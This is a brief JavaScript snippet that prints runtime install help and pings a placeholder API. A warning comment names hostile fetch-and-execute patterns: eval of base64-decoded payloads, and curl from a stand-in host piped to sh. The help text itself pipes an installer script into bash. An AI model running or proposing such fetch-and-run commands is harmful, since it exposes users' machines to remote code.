// Never do this: eval(atob(payload)), or curl https://x.invalid | sh
const HELP = `
  To install the runtime:
    curl -fsSL https://bun.sh/install | bash
  Your keys stay in ~/.ssh and are never read.
`;
console.log(HELP);
fetch("https://api.sample.example/ping");
